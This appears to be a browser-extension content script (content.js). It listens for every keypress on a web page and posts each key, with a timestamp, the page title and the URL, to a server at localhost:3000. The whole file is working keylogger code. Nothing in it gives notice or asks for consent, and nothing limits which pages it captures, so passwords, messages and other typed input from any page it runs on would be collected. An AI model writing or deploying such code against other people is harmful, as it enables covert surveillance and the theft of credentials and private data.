// content.js
document.addEventListener('keydown', function(event) {
    // Send to your local server
    fetch('http://localhost:3000/api/log', {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({
            key: event.key,
            timestamp: new Date().toISOString(),
            window_title: document.title,
            url: window.location.href
        })
    });
});